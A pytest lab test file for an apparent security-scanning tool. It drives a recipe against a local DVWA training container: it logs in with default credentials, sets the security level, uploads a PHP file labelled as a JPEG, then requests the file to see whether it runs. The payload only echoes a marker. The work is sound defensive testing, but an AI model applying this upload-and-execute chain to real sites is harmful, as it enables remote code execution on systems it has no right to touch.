"""A recipe proves DVWA's file upload bug: an anonymous cookie session, then a multipart upload.

The recipe signs in to DVWA carrying the session cookie from step to step
(``keep_cookies``), sets DVWA's security level, uploads a PHP file as
``multipart/form-data`` and requests it. At level low DVWA stores the file
under the web root and runs it; at level high it refuses the upload, so the
same recipe is not vulnerable there.

Opt-in, like the other lab tests:

    BUGGY_LAB=1 uv run pytest packages/buggy/tests/lab/test_recipes_lab.py -q

``BUGGY_LAB_DVWA_URL`` points at a DVWA that is already running (for example
one published on a loopback port, which is how this runs on macOS); without it
the ``dvwa`` service of ``docker-compose.lab.yml`` is started, which needs a
Linux Docker host.
"""

from __future__ import annotations

import json
import os
import re
import shutil
from collections.abc import Iterator
from pathlib import Path
from typing import Any

import pytest

from buggy.capture import recipes
from buggy.capture.gateway import CaptureGateway, Roots

from .test_probes_find_known_bugs import _compose, _container_ip, _wait

ENGAGEMENT = "lab-recipes"
TOKEN = r"user_token' value='([a-f0-9]+)'"

pytestmark = [
    pytest.mark.lab,
    pytest.mark.skipif(
        os.environ.get("BUGGY_LAB") != "1", reason="set BUGGY_LAB=1 to run the lab tests"
    ),
    pytest.mark.skipif(
        not os.environ.get("BUGGY_LAB_DVWA_URL") and shutil.which("docker") is None,
        reason="docker CLI not available",
    ),
]


@pytest.fixture(scope="module")
def dvwa(tmp_path_factory: pytest.TempPathFactory) -> Iterator[tuple[CaptureGateway, str]]:
    url = os.environ.get("BUGGY_LAB_DVWA_URL", "").rstrip("/")
    if not url:
        up = _compose("up", "-d", "--no-deps", "dvwa", env=dict(os.environ))
        if up.returncode != 0:
            pytest.skip(f"could not start the dvwa container:\n{up.stderr[-800:]}")
        url = f"http://{_container_ip('dvwa')}"
    if not _wait(f"{url}/login.php"):
        pytest.skip("dvwa is not reachable from the host (needs a Linux Docker host)")
    home: Path = tmp_path_factory.mktemp("lab-recipes")
    roots = Roots(control=home / "control", audit=home / "audit", data=home / "capture")
    (roots.control / ENGAGEMENT).mkdir(parents=True)
    (roots.control / ENGAGEMENT / "roe.json").write_text(
        json.dumps(
            {
                "machine_enforcement": {
                    "mode": "enforce",
                    "in_scope": [url.split("//")[1].split(":")[0]],
                },
                # A local training target on a private or loopback address.
                "network": {"allow_private_targets": True},
                "approvals": {"state_changing": "not_required"},
                "pipeline": {"rate_limit_rps": 50},
            }
        )
    )
    gateway = CaptureGateway(roots)
    setup = gateway.send(ENGAGEMENT, "GET", f"{url}/setup.php")
    token = re.search(TOKEN, setup.response_body.decode())
    assert token is not None, "DVWA's setup page has no user_token"
    gateway.send(
        ENGAGEMENT,
        "POST",
        f"{url}/setup.php",
        headers={
            "Cookie": setup.response_headers["Set-Cookie"].split(";")[0],
            "Content-Type": "application/x-www-form-urlencoded",
        },
        body=f"create_db=Create&user_token={token.group(1)}",
    )
    yield gateway, url
    gateway.store.close()


def upload_recipe(url: str, level: str, *, keep_cookies: bool = True) -> dict[str, Any]:
    form = {"Content-Type": "application/x-www-form-urlencoded"}
    token = {"from": "regex", "pattern": TOKEN}
    return {
        "name": f"dvwa-php-upload-{level}",
        "class": "file_handling",
        "title": "The upload form stores a PHP file under the web root, where it runs",
        "endpoint": f"{url}/vulnerabilities/upload/",
        "remediation": "Accept only image types by content, rename uploads and keep them "
        "outside the web root.",
        "keep_cookies": keep_cookies,
        "steps": [
            {"id": "login-page", "method": "GET", "url": f"{url}/login.php",
             "extract": {"login_token": token}},
            {"id": "login", "method": "POST", "url": f"{url}/login.php", "headers": form,
             "body": "username=admin&password=password&Login=Login&user_token={{login_token}}"},
            {"id": "level-page", "method": "GET", "url": f"{url}/security.php",
             "extract": {"level_token": token}},
            {"id": "level", "method": "POST", "url": f"{url}/security.php", "headers": form,
             "body": f"security={level}&seclev_submit=Submit&user_token={{{{level_token}}}}"},
            {"id": "upload", "method": "POST", "url": f"{url}/vulnerabilities/upload/",
             "body": {"MAX_FILE_SIZE": "100000", "Upload": "Upload"},
             "files": {"uploaded": {"filename": "probe-{{rand}}.php", "content_type": "image/jpeg",
                                    # Only running the file joins the marker's two halves.
                                    "content": "<?php echo 'marker-' . 'ran-{{rand}}'; ?>\n"}}},
            {"id": "run", "method": "GET", "url": f"{url}/hackable/uploads/probe-{{{{rand}}}}.php"},
            {"id": "missing", "method": "GET",
             "url": f"{url}/hackable/uploads/missing-{{{{rand}}}}.php"},
        ],
        "verdict": {
            "vulnerable_if": [{"step": "run", "body_contains": "marker-ran-{{rand}}"}],
            # Signed in (the form answered instead of a redirect to the login page),
            # and an upload that was never made is not found.
            "control": [{"step": "upload", "status": 200}, {"step": "missing", "status": 404}],
        },
    }  # fmt: skip


def _run(dvwa: tuple[CaptureGateway, str], recipe: dict[str, Any]) -> dict[str, Any]:
    gateway, _url = dvwa
    return recipes.execute(gateway, ENGAGEMENT, recipes.validate(recipe))


def test_a_php_file_uploaded_at_level_low_runs(dvwa: tuple[CaptureGateway, str]) -> None:
    result = _run(dvwa, upload_recipe(dvwa[1], "low"))
    assert result["vulnerable"] is True, result


def test_level_high_refuses_the_php_file(dvwa: tuple[CaptureGateway, str]) -> None:
    result = _run(dvwa, upload_recipe(dvwa[1], "high"))
    assert result["vulnerable"] is False, result


def test_without_the_cookie_session_the_check_cannot_be_made(
    dvwa: tuple[CaptureGateway, str],
) -> None:
    result = _run(dvwa, upload_recipe(dvwa[1], "low", keep_cookies=False))
    assert result["outcome"] == recipes.PRECONDITION_FAILED, result
